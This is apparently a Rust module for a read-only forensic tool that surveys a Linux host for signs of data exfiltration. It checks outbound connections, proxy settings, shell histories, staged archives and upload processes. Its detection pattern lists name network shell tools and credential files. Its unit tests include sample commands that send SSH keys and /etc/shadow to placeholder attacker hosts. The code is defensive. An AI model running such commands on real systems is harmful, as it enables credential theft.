//! 数据外泄面取证：外联连接、DNS/代理配置、登录与 shell 历史、压缩/加密暂存
//! 文件以及可疑上传进程（只读，输出全部脱敏）。

use crate::tools::network;
use crate::tools::util::{arg_u64, home_dir, redact_secrets, sanitize, truncate};
use serde_json::{Value, json};
use std::collections::HashSet;
use std::fs;
use std::io::{Read, Seek, SeekFrom};
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

const HISTORY_TAIL_BYTES: u64 = 512 * 1024;

fn now_unix() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

fn mode_string(mode: u32) -> String {
    format!("{:04o}", mode & 0o7777)
}

fn consider_network(limit: usize) -> (Vec<Value>, usize, usize) {
    let connections = network::list_connections(1200);
    let rows = connections
        .get("connections")
        .and_then(Value::as_array)
        .cloned()
        .unwrap_or_default();
    let mut out = Vec::new();
    let mut total = 0usize;
    let mut loopback_skipped = 0usize;
    for row in rows {
        let state = row.get("state").and_then(Value::as_str).unwrap_or("");
        if state != "ESTABLISHED" && state != "SYN_SENT" {
            continue;
        }
        let loopback = row
            .get("loopback")
            .and_then(Value::as_bool)
            .unwrap_or(false);
        if loopback {
            loopback_skipped += 1;
            continue;
        }
        total += 1;
        if out.len() < limit {
            out.push(row);
        }
    }
    (out, total, loopback_skipped)
}

fn dns_and_proxy() -> Value {
    let mut dns = json!({});
    for path in ["/etc/resolv.conf", "/etc/hosts"] {
        let target = fs::read_link(path)
            .ok()
            .map(|p| p.display().to_string());
        match fs::metadata(path) {
            Ok(meta) => {
                let text = fs::read_to_string(path).unwrap_or_default();
                let mut lines: Vec<String> = Vec::new();
                for line in text.lines() {
                    let trimmed = line.trim();
                    if trimmed.is_empty() || trimmed.starts_with('#') {
                        continue;
                    }
                    if path == "/etc/hosts" && trimmed.starts_with("127.") {
                        continue;
                    }
                    lines.push(truncate(&sanitize(trimmed), 240));
                    if lines.len() >= 40 {
                        break;
                    }
                }
                let key = if path == "/etc/resolv.conf" { "resolv_conf" } else { "hosts_extra" };
                dns[key] = json!({
                    "path": path,
                    "symlink_target": target,
                    "mode": mode_string(meta.mode()),
                    "uid": meta.uid(),
                    "mtime_unix": meta.mtime(),
                    "ctime_unix": meta.ctime(),
                    "lines": lines,
                });
            }
            Err(_) => {}
        }
    }
    let mut proxy: Vec<Value> = Vec::new();
    const PROXY_KEYS: [&str; 8] = [
        "HTTP_PROXY",
        "HTTPS_PROXY",
        "ALL_PROXY",
        "NO_PROXY",
        "http_proxy",
        "https_proxy",
        "all_proxy",
        "no_proxy",
    ];
    for key in PROXY_KEYS {
        if let Ok(value) = std::env::var(key) {
            proxy.push(json!({
                "key": key,
                "value": sanitize(&redact_secrets(&value)),
                "source": "audit process",
            }));
        }
    }
    for pid in ["1"] {
        if let Ok(raw) = fs::read(format!("/proc/{pid}/environ")) {
            for part in raw.split(|b| *b == 0) {
                let text = String::from_utf8_lossy(part);
                if let Some((key, _)) = text.split_once('=')
                    && PROXY_KEYS.contains(&key)
                    && !proxy.iter().any(|row| row["key"] == key)
                {
                    proxy.push(json!({
                        "key": key,
                        "value": sanitize(&redact_secrets(&text)),
                        "source": format!("/proc/{pid}/environ"),
                    }));
                }
            }
        }
    }
    for path in ["/etc/environment"] {
        if let Ok(text) = fs::read_to_string(path) {
            for line in text.lines() {
                let trimmed = line.trim();
                if let Some((key, _)) = trimmed.split_once('=')
                    && PROXY_KEYS.contains(&key)
                    && !proxy.iter().any(|row| row["key"] == key)
                {
                    proxy.push(json!({
                        "key": key,
                        "value": sanitize(&redact_secrets(trimmed)),
                        "source": path,
                    }));
                }
            }
        }
    }
    json!({ "dns": dns, "proxy_settings": proxy })
}

fn user_homes() -> Vec<PathBuf> {
    let mut homes: Vec<PathBuf> = Vec::new();
    if let Ok(passwd) = fs::read_to_string("/etc/passwd") {
        for line in passwd.lines() {
            let fields: Vec<&str> = line.split(':').collect();
            if fields.len() >= 7 {
                let home = fields[5].trim();
                if home.starts_with('/') && Path::new(home).is_dir() {
                    homes.push(PathBuf::from(home));
                }
            }
        }
    }
    if let Ok(entries) = fs::read_dir("/home") {
        for entry in entries.filter_map(Result::ok) {
            if entry.path().is_dir() {
                homes.push(entry.path());
            }
        }
    }
    if let Some(home) = home_dir() {
        homes.push(home);
    }
    homes.sort();
    homes.dedup();
    homes
}

fn suspicious_history_line(line: &str) -> bool {
    const PATTERNS: [&str; 42] = [
        "curl ", "wget ", "scp ", "sftp ", "rsync ", "nc ", "ncat ", "netcat", "socat ",
        "ssh -r", "ssh -l", "ssh -d", "ssh ", "base64", "tar ", "zip ", "gzip ", "7z ",
        "openssl enc", "gpg ", "aws s3", "gsutil", "rclone", "docker push", "git push",
        "ftp ", "telnet", "dev/tcp", "http.server", "post ", "/etc/shadow", "/etc/passwd",
        "authorized_keys", "id_rsa", ".ssh/", "cookies", "login data", ".kdbx", ".aws/credentials",
        ".config/gcloud", "wallet.dat", "mimikatz",
    ];
    let lower = line.to_ascii_lowercase();
    PATTERNS.iter().any(|pattern| lower.contains(pattern))
}

fn collect_histories(
    limit: usize,
    notes: &mut Vec<String>,
) -> (Vec<Value>, Vec<Value>, usize, usize) {
    let mut rows: Vec<Value> = Vec::new();
    let mut matched_total = 0usize;
    let mut files_scanned = 0usize;
    let mut files_meta: Vec<Value> = Vec::new();
    let mut seen: HashSet<PathBuf> = HashSet::new();
    for home in user_homes() {
        for relative in [
            ".bash_history",
            ".zsh_history",
            ".local/share/fish/fish_history",
            ".python_history",
            ".mysql_history",
            ".psql_history",
        ] {
            let path = home.join(relative);
            if !seen.insert(path.clone()) {
                continue;
            }
            let Ok(meta) = fs::metadata(&path) else {
                continue;
            };
            if !meta.is_file() {
                continue;
            }
            files_scanned += 1;
            files_meta.push(json!({
                "path": path.display().to_string(),
                "size": meta.len(),
                "mode": mode_string(meta.mode()),
                "uid": meta.uid(),
                "mtime_unix": meta.mtime(),
                "ctime_unix": meta.ctime(),
            }));
            let mut file = match fs::File::open(&path) {
                Ok(file) => file,
                Err(error) => {
                    if error.kind() == std::io::ErrorKind::PermissionDenied {
                        notes.push(format!("permission denied reading {}", path.display()));
                    }
                    continue;
                }
            };
            if meta.len() > HISTORY_TAIL_BYTES {
                let _ = file.seek(SeekFrom::Start(meta.len() - HISTORY_TAIL_BYTES));
            }
            let mut data = Vec::new();
            let _ = file.take(HISTORY_TAIL_BYTES).read_to_end(&mut data);
            let text = String::from_utf8_lossy(&data);
            let mut lines = text.lines();
            if meta.len() > HISTORY_TAIL_BYTES {
                lines.next();
            }
            for line in lines {
                let trimmed = line.trim();
                if trimmed.is_empty() || !suspicious_history_line(trimmed) {
                    continue;
                }
                matched_total += 1;
                if rows.len() < limit {
                    rows.push(json!({
                        "path": path.display().to_string(),
                        "line": truncate(&sanitize(&redact_secrets(trimmed)), 400),
                    }));
                }
            }
        }
    }
    (files_meta, rows, matched_total, files_scanned)
}

fn archive_like(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    const EXTENSIONS: [&str; 21] = [
        ".zip", ".tar", ".tar.gz", ".tgz", ".tar.bz2", ".tar.xz", ".gz", ".bz2", ".xz",
        ".zst", ".7z", ".rar", ".cab", ".gpg", ".age", ".enc", ".pgp", ".kdbx", ".sql",
        ".dump", ".iso",
    ];
    EXTENSIONS.iter().any(|ext| lower.ends_with(ext))
}

fn collect_staged(
    hours: i64,
    min_mb: u64,
    limit: usize,
    notes: &mut Vec<String>,
) -> (Vec<Value>, usize, bool) {
    let cutoff = now_unix() - hours * 3600;
    let min_bytes = min_mb.saturating_mul(1024 * 1024);
    let mut roots: Vec<PathBuf> = vec![
        PathBuf::from("/tmp"),
        PathBuf::from("/var/tmp"),
        PathBuf::from("/dev/shm"),
        PathBuf::from("/var/backups"),
        PathBuf::from("/opt"),
        PathBuf::from("/srv"),
    ];
    for home in user_homes() {
        roots.push(home.join("Downloads"));
        roots.push(home.join("Desktop"));
        roots.push(home.join("Documents"));
        roots.push(home);
    }
    roots.sort();
    roots.dedup();

    let mut rows: Vec<(i64, Value)> = Vec::new();
    let mut total = 0usize;
    let mut truncated_walk = false;
    let mut seen: HashSet<PathBuf> = HashSet::new();
    for root in roots {
        if !root.is_dir() {
            continue;
        }
        let mut stack = vec![(root.clone(), 0usize)];
        let mut seen_entries = 0usize;
        while let Some((dir, depth)) = stack.pop() {
            if depth > 4 || seen_entries > 20_000 {
                truncated_walk = true;
                continue;
            }
            let Ok(entries) = fs::read_dir(&dir) else {
                continue;
            };
            for entry in entries.filter_map(Result::ok) {
                seen_entries += 1;
                if seen_entries > 20_000 {
                    truncated_walk = true;
                    break;
                }
                let path = entry.path();
                let Ok(file_type) = entry.file_type() else {
                    continue;
                };
                if file_type.is_dir() {
                    let name = path
                        .file_name()
                        .and_then(|n| n.to_str())
                        .unwrap_or_default();
                    if !matches!(name, ".git" | "node_modules" | "target" | ".cargo" | "snap") {
                        stack.push((path, depth + 1));
                    }
                    continue;
                }
                if !file_type.is_file() || !seen.insert(path.clone()) {
                    continue;
                }
                let Ok(meta) = fs::symlink_metadata(&path) else {
                    continue;
                };
                let mtime = meta.mtime();
                let ctime = meta.ctime();
                if mtime < cutoff && ctime < cutoff {
                    continue;
                }
                let name = path
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or_default();
                let archive = archive_like(name);
                let large = meta.len() >= min_bytes;
                if !archive && !large {
                    continue;
                }
                total += 1;
                let sort_key = mtime.max(ctime);
                if rows.len() < 4000 {
                    rows.push((
                        sort_key,
                        json!({
                            "path": path.display().to_string(),
                            "size": meta.len(),
                            "mode": mode_string(meta.mode()),
                            "uid": meta.uid(),
                            "mtime_unix": mtime,
                            "ctime_unix": ctime,
                            "archive_like": archive,
                            "large": large,
                        }),
                    ));
                }
            }
        }
    }
    rows.sort_by_key(|(key, _)| std::cmp::Reverse(*key));
    let total_found = rows.len().max(total);
    let rows: Vec<Value> = rows.into_iter().take(limit).map(|(_, row)| row).collect();
    if truncated_walk {
        notes.push("staged-file walk hit a directory/entry cap; some locations were skipped".to_string());
    }
    if total_found < total {
        notes.push("staged-file candidates exceeded the internal buffer; some were dropped".to_string());
    }
    (rows, total, truncated_walk)
}

fn upload_processes(limit: usize) -> (Vec<Value>, usize) {
    let mut rows = Vec::new();
    let mut total = 0usize;
    let Ok(entries) = fs::read_dir("/proc") else {
        return (rows, total);
    };
    for entry in entries.filter_map(Result::ok) {
        let Some(pid) = entry
            .file_name()
            .to_str()
            .and_then(|name| name.parse::<u32>().ok())
        else {
            continue;
        };
        let Ok(raw) = fs::read(format!("/proc/{pid}/cmdline")) else {
            continue;
        };
        if raw.is_empty() {
            continue;
        }
        let cmdline = raw
            .split(|b| *b == 0)
            .filter(|part| !part.is_empty())
            .map(|part| String::from_utf8_lossy(part).to_string())
            .collect::<Vec<_>>()
            .join(" ");
        let lower = cmdline.to_ascii_lowercase();
        const PATTERNS: [&str; 18] = [
            "scp ", "sftp ", "rsync ", "rclone ", "aws s3", "gsutil", "nc -", "ncat ",
            "socat ", "curl -f", "curl --form", "curl -t", "wget --post", "python -m http.server",
            "base64", "openssl enc", "gpg --encrypt", "tar czf",
        ];
        if !PATTERNS.iter().any(|pattern| lower.contains(pattern)) {
            continue;
        }
        total += 1;
        if rows.len() >= limit {
            continue;
        }
        let exe = fs::read_link(format!("/proc/{pid}/exe"))
            .map(|path| truncate(&sanitize(&path.display().to_string()), 300))
            .ok();
        let uid = fs::read_to_string(format!("/proc/{pid}/status"))
            .ok()
            .and_then(|status| {
                status
                    .lines()
                    .find(|line| line.starts_with("Uid:"))
                    .and_then(|line| line.split_whitespace().nth(1))
                    .and_then(|value| value.parse::<u32>().ok())
            });
        let comm = fs::read_to_string(format!("/proc/{pid}/comm"))
            .map(|s| sanitize(s.trim()))
            .unwrap_or_else(|_| "?".to_string());
        rows.push(json!({
            "pid": pid,
            "name": comm,
            "uid": uid,
            "exe": exe,
            "cmdline": truncate(&sanitize(&redact_secrets(&cmdline)), 700),
        }));
    }
    (rows, total)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn history_patterns_cover_common_exfiltration_commands() {
        assert!(suspicious_history_line("scp ~/.ssh/id_rsa attacker@1.2.3.4:/tmp/"));
        assert!(suspicious_history_line("tar czf /tmp/loot.tgz /home/user/Documents"));
        assert!(suspicious_history_line("cat /etc/shadow | base64 | curl -F file=@- http://x"));
        assert!(suspicious_history_line("aws s3 cp backup.zip s3://bucket"));
        assert!(!suspicious_history_line("ls -la /home/user"));
        assert!(!suspicious_history_line("git status"));
    }

    #[test]
    fn archive_extensions_are_detected() {
        assert!(archive_like("backup.tar.gz"));
        assert!(archive_like("loot.ZIP"));
        assert!(archive_like("secrets.kdbx"));
        assert!(archive_like("db.sql"));
        assert!(!archive_like("notes.txt"));
        assert!(!archive_like("plain"));
    }
}

pub(crate) fn collect_exfiltration(args: &Value) -> Value {
    let limit = arg_u64(args, "limit").unwrap_or(200).clamp(1, 1000) as usize;
    let hours = arg_u64(args, "hours").unwrap_or(168).clamp(1, 2160) as i64;
    let min_mb = arg_u64(args, "min_size_mb").unwrap_or(20).clamp(1, 100_000);
    let mut notes: Vec<String> = Vec::new();

    let (egress, egress_total, loopback_skipped) = consider_network(limit.min(200));
    let dns_proxy = dns_and_proxy();
    let (history_files, history_rows, history_matched, files_scanned) =
        collect_histories(limit, &mut notes);
    let (staged_rows, staged_total, _walk_truncated) =
        collect_staged(hours, min_mb, limit, &mut notes);
    let (upload_rows, upload_total) = upload_processes(limit.min(120));

    if egress_total == 0 {
        notes.push(format!(
            "{loopback_skipped} loopback established connection(s) were skipped; no non-loopback established sessions observed"
        ));
    }
    json!({
        "egress_connections_total": egress_total,
        "egress_connections": egress,
        "dns_and_proxy": dns_proxy,
        "shell_histories_scanned": files_scanned,
        "shell_history_files": history_files,
        "shell_history_matched_total": history_matched,
        "shell_history_events": history_rows,
        "staged_window_hours": hours,
        "staged_min_size_mb": min_mb,
        "staged_files_total": staged_total,
        "staged_files": staged_rows,
        "upload_processes_total": upload_total,
        "upload_processes": upload_rows,
        "truncated": egress_total > 200 || history_matched > limit || staged_total > limit || upload_total > 120,
        "coverage": notes,
    })
}
